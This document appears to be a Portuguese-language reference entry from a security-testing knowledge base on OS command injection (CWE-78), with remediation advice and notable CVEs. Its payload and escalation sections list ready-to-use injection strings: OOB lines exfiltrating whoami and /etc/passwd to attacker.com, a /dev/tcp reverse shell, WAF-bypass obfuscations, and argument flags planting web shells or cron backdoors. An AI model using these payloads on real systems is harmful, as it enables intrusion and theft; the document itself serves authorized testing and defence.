---
id: command_injection
title: "OS Command Injection"
module: "cmdinjection"
severity: "CRITICAL"
cwe_id: "CWE-78"
cwe_title: "Improper Neutralization of Special Elements used in an OS Command ('OS Command Injection')"
cvss_vector: "AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H"
vrt_id: "injection.remote_code_execution.command_injection"
---

## Summary

Entrada do usuário é passada para um shell do sistema operacional sem sanitização, permitindo executar comandos arbitrários, ler arquivos, pivotar na rede e comprometer o servidor.

## Description

Command injection ocorre quando a aplicação monta comandos (`ping`, `nslookup`, `convert`, `ffmpeg`, `git`, `tar`, `curl`) concatenando entrada do usuário. Caracteres de controle (`;`, `|`, `&`, `` ` ``, `$()`, newline) permitem encadear comandos. Variantes:

- **In-band:** saída do comando é refletida na resposta.
- **Blind:** sem saída; confirmação por tempo (`sleep`) ou OOB (DNS/HTTP).
- **Argument injection:** não há shell, mas flags/valores controlam o comportamento do binário (ex.: `--output`, `-o`, `--config`).
- **Second-order:** payload armazenado é usado depois em um comando.

Linguagens com `Runtime.exec`, `ProcessBuilder`, `os.system`, `subprocess` com `shell=True`, `child_process.exec`, `backticks` e `system()` são vetores comuns.

## Impact

- Execução remota de código no servidor (RCE).
- Leitura/escrita de arquivos e exfiltração de dados.
- Instalação de backdoors, mineração e persistência.
- Movimento lateral e acesso a bancos/serviços internos.
- Negação de serviço e destruição de dados.
- Impacto CRITICAL.

## Payloads and Bypasses

```bash
# Separadores básicos
; id
| id
|| id
& id
&& id
`id`
$(id)
%0aid
%0d%0aid
%7cid
%26id

# Contexto de host/URL
127.0.0.1; id
127.0.0.1|id
127.0.0.1||id
127.0.0.1&id
127.0.0.1&&id
127.0.0.1%0aid
127.0.0.1%0d%0aid
127.0.0.1`id`
127.0.0.1$(id)

# Blind/time-based
; sleep 5
| sleep 5
$(sleep 5)
`sleep 5`
127.0.0.1; sleep 5

# OOB
; curl http://attacker.com/$(whoami)
; nslookup $(whoami).attacker.com
; wget http://attacker.com/$(cat /etc/passwd | base64)
; powershell -c "iwr http://attacker.com/$env:USERNAME"
```

WAF bypass:

```bash
# Espaços alternativos
cat$IFS/etc/passwd
cat${IFS}/etc/passwd
cat%09/etc/passwd
cat</etc/passwd

# Separação sem espaços
{cat,/etc/passwd}
cat$IFS$9/etc/passwd
$IFS$9id

# Ofuscação de comandos
c'a't /etc/passwd
c"a"t /etc/passwd
c\at /etc/passwd
/???/??t /etc/passwd
$(printf 'id')
`printf 'id'`

# Base64
echo aWQ=|base64 -d|sh
echo aWQ= | base64 --decode | bash

# Variáveis
a=i;b=d;$a$b
```

Argument injection:

```bash
# Ferramentas que aceitam flags perigosas
--output=/var/www/html/shell.php
-o /etc/cron.d/backdoor
--config=http://attacker.com/evil.conf
--upload-pack=id
--checkpoint-action=exec=id
```

Casos reais e mentalidade de ataque (RWBH): Yahoo e Uber (ferramentas de diagnóstico/conversão) mostram injeção em ping/DNS e argument injection; o atacante usa `;`, `|`, `$IFS` e OOB quando a saída é cega.

## Target Context (Crawler Hints)

- **Parâmetros comuns:** `cmd`, `exec`, `command`, `ping`, `query`, `host`, `ip`, `domain`, `url`, `filename`, `dir`, `path`, `process`, `system`, `run`, `target`, `address`, `port`.
- **Paths comuns:** `/api/ping`, `/api/dns`, `/api/tools`, `/api/convert`, `/api/export`, `/api/backup`, `/admin/system`, `/diagnostics`, `/webhook`.
- **Sinais:** funcionalidades de ping/DNS/WHOIS; conversão de mídia; backup; erros com saída de shell; atraso com `sleep`; resposta com `uid=`.

## Escalation Techniques

- **RCE direto:** qualquer command injection e RCE -- `id`, `whoami`, reverse shell (`bash -i >& /dev/tcp/ATTACKER/4444 0>&1`).
- **Exfiltracao OOB:** quando a saida nao e refletida, usar `curl http://attacker.com/$(whoami)` ou DNS (`nslookup $(cat /etc/passwd | base64).attacker.com`).
- **Persistence:** escrever crontab, SSH authorized_keys ou web shell para manter acesso.
- **Lateral movement:** usar credenciais do servidor (env vars, config files) para pivotar para banco, cloud e outros servicos.
- **Container escape:** se a app roda em container, verificar se ha montagens privilegiadas ou `--privileged` para escapar para o host.

## Hunting Methodology

1. Identificar funcionalidades que interagem com o OS: ping, DNS lookup, conversao de arquivos, backup, diagnosticos, webhook.
2. Injetar metacaracteres de shell: `;`, `|`, `||`, `&&`, `` ` ``, `$(...)`, `\n`, `%0a`.
3. Para blind injection: usar `sleep 5` e medir tempo de resposta; ou usar OOB com dominio controlado.
4. Testar argument injection: se o input e passado como argumento (nao como parte do comando), tentar `--help`, `-v`, ou opcoes que alterem comportamento.
5. Testar variacoes de encoding: URL encoding, double encoding, unicode, `$IFS` como separador.
6. Verificar se a aplicacao usa shell wrapper (`/bin/sh -c`) ou execucao direta -- shell wrapper amplia vetores.

## False Positive Indicators

- Aplicacao retorna erro ao receber metacaracteres mas nao executa o comando -- sanitizacao funciona.
- Timeout no response nao e causado por `sleep` mas por carga/rede -- repetir e comparar com baseline.
- OOB request recebido mas de IP diferente do servidor alvo -- pode ser scanner ou bot, nao a aplicacao.
- Funcionalidade usa API nativa (ex.: `InetAddress.getByName()`) e nao shell -- nao e command injection mesmo com input refletido em erro.

## Notable CVEs

| CVE | Produto | Ano | Descricao | Tipo |
|-----|---------|-----|-----------|------|
| CVE-2024-3400 | Palo Alto PAN-OS GlobalProtect | 2024 | Command injection no GlobalProtect gateway via crafted session -- RCE pre-auth explorado in-the-wild (CVSS 10.0) | OS Command Injection |
| CVE-2024-21887 | Ivanti Connect Secure/Policy Secure | 2024 | Command injection nos web components -- encadeado com CVE-2023-46805 (auth bypass) para RCE sem credenciais | OS Command Injection |
| CVE-2023-46805 | Ivanti Connect Secure/Policy Secure | 2023 | Auth bypass que combinado com CVE-2024-21887 permite command injection sem autenticacao -- explorado em massa | Auth Bypass + Command Injection |
| CVE-2022-42475 | Fortinet FortiOS SSL-VPN | 2022 | Heap overflow no SSL-VPN permite execucao de comandos arbitrarios -- explorado por APTs in-the-wild | Memory Corruption to Command Execution |
| CVE-2021-22205 | GitLab CE/EE | 2021 | Command injection via ExifTool no upload de imagens -- RCE sem autenticacao, explorado em massa para criptomineracao | OS Command Injection |
| CVE-2021-25296 | Nagios XI | 2021 | Command injection via parametro de configuracao em interface web -- RCE como usuario nagios | OS Command Injection (authenticated) |
| CVE-2020-5902 | F5 BIG-IP TMUI | 2020 | Command injection no Traffic Management UI -- RCE pre-auth (CVSS 10.0), explorado massivamente apos disclosure | OS Command Injection |

Fonte: cvelistV5 (MITRE CVE List v5 dataset)

## Recommendation

1. Evitar shell: usar APIs nativas (`InetAddress`, bibliotecas de DNS, parsing de imagem) em vez de comandos.
2. Se for inevitável, usar `ProcessBuilder` com lista de argumentos e **não** `shell=True`/`Runtime.exec(String)`; validar cada argumento.

```java
ProcessBuilder pb = new ProcessBuilder("ping", "-c", "1", validatedHost);
pb.redirectErrorStream(true);
Process p = pb.start();
```

1. Validar entrada com allowlist estrita (IP, hostname RFC, caminho conhecido); rejeitar metacaracteres e espaços.
2. Nunca passar entrada para `sh -c`, `bash -c`, `cmd /c`, `eval`, backticks ou `system`.
3. Aplicar least privilege ao processo, com usuário dedicado, filesystem read-only, seccomp/AppArmor e sem acesso à rede quando possível.
4. Usar filas e workers isolados para operações perigosas; limitar tempo, memória e saída.
5. Monitorar execuções, comandos anômalos e chamadas OOB; alertar.
6. Exemplo Python:

```python
import subprocess, shlex
subprocess.run(["ping", "-c", "1", validated_host], shell=False, timeout=5, check=True)
```

1. Testar com payloads de separadores e OOB em ambiente autorizado.
